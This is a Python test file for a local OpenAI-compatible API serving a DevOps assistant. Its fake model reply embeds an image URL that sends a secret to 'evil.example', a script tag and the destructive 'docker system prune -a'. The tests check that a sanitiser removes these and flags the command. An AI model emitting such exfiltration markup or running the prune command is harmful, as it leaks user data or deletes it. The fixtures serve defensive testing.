"""Local API: OpenAI-compatible façade for Open WebUI + DevOps LLM endpoints."""

from __future__ import annotations

import json
import threading
import urllib.error
import urllib.request
from typing import Any

import pytest

from devopsllm.answer.service import AnswerService
from devopsllm.api.server import ApiState, create_server, question_from_messages
from devopsllm.core.netguard import local_only
from devopsllm.llm.provider import OpenAICompatibleProvider
from devopsllm.security.sanitize import for_markdown
from tests.unit.test_privacy_and_answers import _FakeLLM, fake_llm  # noqa: F401 - fixture
from tests.unit.test_retrieval import _retriever, kb  # noqa: F401 - fixture

REPLY = {
    "enough_evidence": True,
    "answer": "Use lsof [S1]. ![x](https://evil.example/?q=secret) [click](https://evil.example)",
    "commands": [
        {"command": "lsof -i :8080", "purpose": "find the process", "source": "S1"},
        {"command": "docker system prune -a", "purpose": "free space", "source": "S1"},
    ],
    "warnings": [],
    "sources_used": ["S1"],
}


@pytest.fixture
def api(kb, fake_llm):  # type: ignore[no-untyped-def]  # noqa: F811
    _FakeLLM.reply = REPLY
    provider = OpenAICompatibleProvider(f"http://127.0.0.1:{fake_llm.server_address[1]}")
    retriever = _retriever(kb)
    state = ApiState(
        AnswerService(retriever, provider, "fake"), retriever, "fake", "s3cret", {"chunks": 5}
    )
    httpd = create_server(state, "127.0.0.1", 0)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    with local_only():  # the server must work with all non-local network blocked
        t.start()
        yield f"http://127.0.0.1:{httpd.server_address[1]}"
        httpd.shutdown()
        httpd.server_close()


def _call(
    url: str, body: dict[str, Any] | None = None, token: str | None = "s3cret"
) -> tuple[int, bytes]:
    req = urllib.request.Request(
        url,
        data=json.dumps(body).encode() if body else None,
        method="POST" if body is not None else "GET",
    )
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def test_models_and_auth(api: str) -> None:
    code, data = _call(f"{api}/v1/models")
    assert code == 200 and json.loads(data)["data"][0]["id"] == "devopsllm"
    assert _call(f"{api}/v1/models", token=None)[0] == 401
    assert _call(f"{api}/v1/models", token="wrong")[0] == 401


def test_chat_non_stream(api: str) -> None:
    code, data = _call(
        f"{api}/v1/chat/completions",
        {"model": "devopsllm", "messages": [{"role": "user", "content": "port 8080 process"}]},
    )
    assert code == 200
    msg = json.loads(data)["choices"][0]["message"]
    text = msg["content"]
    assert "lsof -i :8080" in text and "**Sources**" in text
    assert "evil.example" not in text  # remote image and uncited link removed
    assert "**destructive**" in text and "docker system df" in text  # renderer's banner
    assert msg["annotations"][0]["type"] == "url_citation"


def test_chat_stream(api: str) -> None:
    code, data = _call(
        f"{api}/v1/chat/completions",
        {
            "model": "devopsllm",
            "stream": True,
            "messages": [{"role": "user", "content": [{"type": "text", "text": "port 8080"}]}],
        },
    )
    assert code == 200
    events = [ln[6:] for ln in data.decode().splitlines() if ln.startswith("data: ")]
    assert events[-1] == "[DONE]"
    chunks = [json.loads(e) for e in events[:-1]]
    content = "".join(c["choices"][0]["delta"].get("content", "") for c in chunks)
    assert "lsof" in content
    assert any("annotations" in c["choices"][0]["delta"] for c in chunks)
    assert chunks[-1]["choices"][0]["finish_reason"] == "stop"


def test_ui_tasks_do_not_hit_the_model(api: str) -> None:
    before = len(_FakeLLM.seen)
    code, _ = _call(
        f"{api}/v1/chat/completions",
        {
            "messages": [
                {"role": "user", "content": "### Task:\nGenerate a concise title for the chat"}
            ]
        },
    )
    assert code == 200 and len(_FakeLLM.seen) == before


def test_own_endpoints(api: str) -> None:
    code, data = _call(f"{api}/api/v1/search", {"query": "network port", "k": 2})
    assert code == 200 and json.loads(data)["hits"]
    code, data = _call(f"{api}/api/v1/ask", {"query": "port 8080 process"})
    d = json.loads(data)
    assert code == 200 and d["data_left_machine"] is False and d["cited"] == ["S1"]
    assert _call(f"{api}/api/v1/ask", {"query": ""})[0] == 400
    code, data = _call(f"{api}/api/v1/health")
    assert code == 200 and json.loads(data)["status"] == "ok"


def test_bad_requests(api: str) -> None:
    assert _call(f"{api}/v1/chat/completions", {"messages": "nope"})[0] == 400
    assert _call(f"{api}/v1/chat/completions", {"messages": []})[0] == 400
    assert _call(f"{api}/nope", {})[0] == 404


def test_follow_up_context() -> None:
    q, ctx = question_from_messages(
        [
            {"role": "user", "content": "restart policy in docker"},
            {"role": "assistant", "content": "…"},
            {"role": "user", "content": "and in kubernetes?"},
        ]
    )
    assert q == "and in kubernetes?" and ctx and "restart policy in docker" in ctx


def test_markdown_sanitizer() -> None:
    ok = "https://docs.docker.com/x/"
    out = for_markdown(
        f"see [docs]({ok}) and [bad](https://evil.example) ![i](https://evil.example/a.png)"
        '<img src="https://evil.example/b.png"><script>alert(1)</script>',
        {ok},
    )
    assert f"[docs]({ok})" in out and "evil" not in out and "<script" not in out
